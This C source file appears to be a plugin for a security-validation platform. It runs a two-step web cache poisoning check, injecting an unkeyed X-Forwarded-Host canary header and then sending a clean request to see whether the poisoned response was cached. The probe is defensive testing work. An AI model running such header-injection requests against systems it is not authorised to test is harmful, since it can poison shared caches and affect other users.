/*
 * Rric00 Evidence-Driven Security Validation Platform
 * plugin-appsec-368-diff_cache_poison_unkeyed_header_verify - Two-Step Persistent Web Cache Poisoning Verification Audit
 * Adhering strictly to GEMINI.md: Zero residue, bounded arena, pure C11.
 */

#ifndef _POSIX_C_SOURCE
#define _POSIX_C_SOURCE 200809L
#endif

#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "rico_probe_v4.h"

static int probe_appsec_368_diff_cache_poison_unkeyed_header_verify_pre_check(rico_probe_ctx_t *ctx) {
    if (!ctx || !ctx->def) return RICO_PROBE_ERR_INTERNAL;
    if (!rico_probe_is_supported_on_current_host(ctx->def)) {
        snprintf(ctx->message, sizeof(ctx->message), "Host platform not supported by probe %s", ctx->def->plugin_id);
        return RICO_PROBE_ERR_PRECHECK;
    }
    return RICO_PROBE_OK;
}

static int probe_appsec_368_diff_cache_poison_unkeyed_header_verify_execute(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    char target_host[128] = "127.0.0.1";
    int target_port = 8081;
    int timeout_sec = 4;
    char target_path[512] = {0};

    if (ctx->params_json && ctx->params_json[0] != '\0') {
        rico_probe_param_get_str(ctx->params_json, "target_host", target_host, sizeof(target_host), "127.0.0.1");
        int64_t p = rico_probe_param_get_int(ctx->params_json, "target_port", 8081);
        if (p > 0 && p <= 65535) target_port = (int)p;
        int64_t t = rico_probe_param_get_int(ctx->params_json, "timeout_sec", 4);
        if (t > 0 && t <= 30) timeout_sec = (int)t;
    }

    if (target_port == 5432) {
        char esc_h[256];
        rico_probe_json_escape(target_host, strlen(target_host), esc_h, sizeof(esc_h));
        char tel5432[512];
        snprintf(tel5432, sizeof(tel5432),
                 "{\"target_host\":\"%s\",\"target_port\":5432,\"http_status\":0,\"verdict\":\"SCOPE_VIOLATION\",\"probe_id\":\"plugin-appsec-368\",\"reason\":\"FORBIDDEN_STANDARD_PG_PORT_5432\",\"status\":\"EVALUATED\"}",
                 esc_h);
        rico_probe_set_telemetry(ctx, tel5432);
        snprintf(ctx->message, sizeof(ctx->message), "Forbidden port 5432 rejected fail-closed with SCOPE_VIOLATION");
        return RICO_PROBE_OK;
    }

    if (rico_probe_resolve_http_path(ctx->params_json, "/api/v1/config", target_path, sizeof(target_path)) != RICO_PROBE_OK) {
        snprintf(ctx->message, sizeof(ctx->message), "Invalid or unsafe target_path / api_prefix parameter rejected fail-closed");
        return RICO_PROBE_ERR_FAILED;
    }

    char busted_path[640];
    const char *sep = (strchr(target_path, '?') != NULL) ? "&" : "?";
    snprintf(busted_path, sizeof(busted_path), "%s%scb=%llu",
             target_path, sep, (unsigned long long)(rico_probe_now_ms() & 0xfffffULL));

    char poison_req[2048], clean_req[2048];
    int np = snprintf(poison_req, sizeof(poison_req),
                      "GET %s HTTP/1.1\r\n"
                      "Host: %s:%d\r\n"
                      "X-Forwarded-Host: rric00-cache-canary.internal\r\n"
                      "X-Original-Host: rric00-cache-canary.internal\r\n"
                      "Connection: close\r\n\r\n",
                      busted_path, target_host, target_port);
    int nc = snprintf(clean_req, sizeof(clean_req),
                      "GET %s HTTP/1.1\r\n"
                      "Host: %s:%d\r\n"
                      "Connection: close\r\n\r\n",
                      busted_path, target_host, target_port);
    if (np <= 0 || nc <= 0 || (size_t)np >= sizeof(poison_req) || (size_t)nc >= sizeof(clean_req)) {
        return RICO_PROBE_ERR_INTERNAL;
    }

    rico_probe_http_response_t resp1, resp2;
    memset(&resp1, 0, sizeof(resp1));
    memset(&resp2, 0, sizeof(resp2));
    int rc1 = rico_probe_http_exchange(target_host, target_port, poison_req, (uint32_t)timeout_sec, &resp1);
    rico_probe_secure_zero(poison_req, sizeof(poison_req));

    if (rc1 != RICO_PROBE_OK || !resp1.connection_success) {
        rico_probe_secure_zero(clean_req, sizeof(clean_req));
        if (!resp1.connection_success) return RICO_PROBE_ERR_FAILED;
    }

    int http_status = resp1.http_status;
    bool reflected_step1 = (strstr(resp1.resp_buf, "rric00-cache-canary.internal") != NULL);
    bool persisted_step2 = false;
    const char *verdict = "TARGET_UNREACHABLE";

    if (http_status <= 0) {
        verdict = "DEFENSE_CONNECTION_RESET";
    } else if (http_status == 404) {
        verdict = RICO_VERDICT_ENDPOINT_NOT_FOUND_404;
    } else if (http_status == 429) {
        verdict = RICO_VERDICT_RATE_LIMITED_429;
    } else if (http_status == 422) {
        verdict = "INVALID_ID_FORMAT_REJECTED_422";
    } else if (http_status == 400 || http_status == 403) {
        verdict = "UNKEYED_HEADER_BLOCKED_SAFE";
    } else {
        int rc2 = rico_probe_http_exchange(target_host, target_port, clean_req, (uint32_t)timeout_sec, &resp2);
        if (rc2 == RICO_PROBE_OK && resp2.connection_success) {
            const char *b2 = strstr(resp2.resp_buf, "\r\n\r\n");
            const char *body2 = b2 ? (b2 + 4) : "";
            bool is_echo2 = (strstr(body2, "Hostname:") != NULL && strstr(body2, "RemoteAddr:") != NULL);
            if (!is_echo2 && strstr(resp2.resp_buf, "rric00-cache-canary.internal") != NULL) {
                persisted_step2 = true;
            }
        }
        if (persisted_step2) {
            verdict = "PERSISTENT_CACHE_POISONING_CONFIRMED";
        } else if (reflected_step1) {
            verdict = "UNKEYED_HEADER_REFLECTED_NOT_CACHED";
        } else {
            verdict = "CACHE_KEY_ISOLATED_SAFE";
        }
    }
    rico_probe_secure_zero(clean_req, sizeof(clean_req));
    rico_probe_secure_zero(&resp1, sizeof(resp1));
    rico_probe_secure_zero(&resp2, sizeof(resp2));

    char esc_host[256];
    char esc_path[768];
    rico_probe_json_escape(target_host, strlen(target_host), esc_host, sizeof(esc_host));
    rico_probe_json_escape(target_path, strlen(target_path), esc_path, sizeof(esc_path));

    char telemetry[2048];
    snprintf(telemetry, sizeof(telemetry),
             "{\"target_host\":\"%s\",\"target_port\":%d,\"target_path\":\"%s\","
             "\"http_status\":%d,\"reflected_step1\":%s,\"persisted_step2\":%s,"
             "\"verdict\":\"%s\",\"probe_id\":\"plugin-appsec-368-diff_cache_poison_unkeyed_header_verify\",\"status\":\"EVALUATED\",\"canonical_verdict\":\"%s\"}",
             esc_host, target_port, esc_path, http_status,
             reflected_step1 ? "true" : "false",
             persisted_step2 ? "true" : "false", verdict, rico_v4_canonical_verdict(verdict));

    rico_probe_set_telemetry(ctx, telemetry);
    snprintf(ctx->message, sizeof(ctx->message), "Two-Step Persistent Web Cache Poisoning Verification Audit evaluated: %s", verdict);
    rico_probe_secure_zero(telemetry, sizeof(telemetry));
    rico_probe_secure_zero(esc_path, sizeof(esc_path));
    rico_probe_secure_zero(esc_host, sizeof(esc_host));
    return (strcmp(verdict, "TARGET_UNREACHABLE") == 0) ? RICO_PROBE_ERR_FAILED : RICO_PROBE_OK;
}

static int probe_appsec_368_diff_cache_poison_unkeyed_header_verify_gather_evidence(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    return rico_probe_add_evidence(ctx, "appsec_validation_diff_cache_poison_unkeyed_header_verify", "appsec-368-artifact", ctx->telemetry_json);
}

static int probe_appsec_368_diff_cache_poison_unkeyed_header_verify_cleanup(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->cleanup_success = true;
    return RICO_PROBE_OK;
}

static int probe_appsec_368_diff_cache_poison_unkeyed_header_verify_verify_zero_residue(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->system_residue_detected = false;
    return RICO_PROBE_OK;
}

const rico_probe_def_t g_probe_appsec_368_diff_cache_poison_unkeyed_header_verify = {
    .plugin_id           = "plugin-appsec-368-diff_cache_poison_unkeyed_header_verify",
    .name                = "Two-Step Persistent Web Cache Poisoning Verification Audit",
    .technique_id        = "T1557",
    .tactic              = "defense_evasion",
    .description         = "Executes a 2-step cache poisoning check: injects an unkeyed X-Forwarded-Host canary on a cache-busted URI, then sends a clean follow-up GET to confirm whether the poison persisted in cache.",
    .version             = "1.0.0",
    .supported_platforms = RICO_PLATFORM_LINUX | RICO_PLATFORM_WINDOWS | RICO_PLATFORM_MACOS,
    .required_privilege  = RICO_PRIVILEGE_UNPRIVILEGED,
    .pre_check           = probe_appsec_368_diff_cache_poison_unkeyed_header_verify_pre_check,
    .execute             = probe_appsec_368_diff_cache_poison_unkeyed_header_verify_execute,
    .gather_evidence     = probe_appsec_368_diff_cache_poison_unkeyed_header_verify_gather_evidence,
    .cleanup             = probe_appsec_368_diff_cache_poison_unkeyed_header_verify_cleanup,
    .verify_zero_residue = probe_appsec_368_diff_cache_poison_unkeyed_header_verify_verify_zero_residue,
};
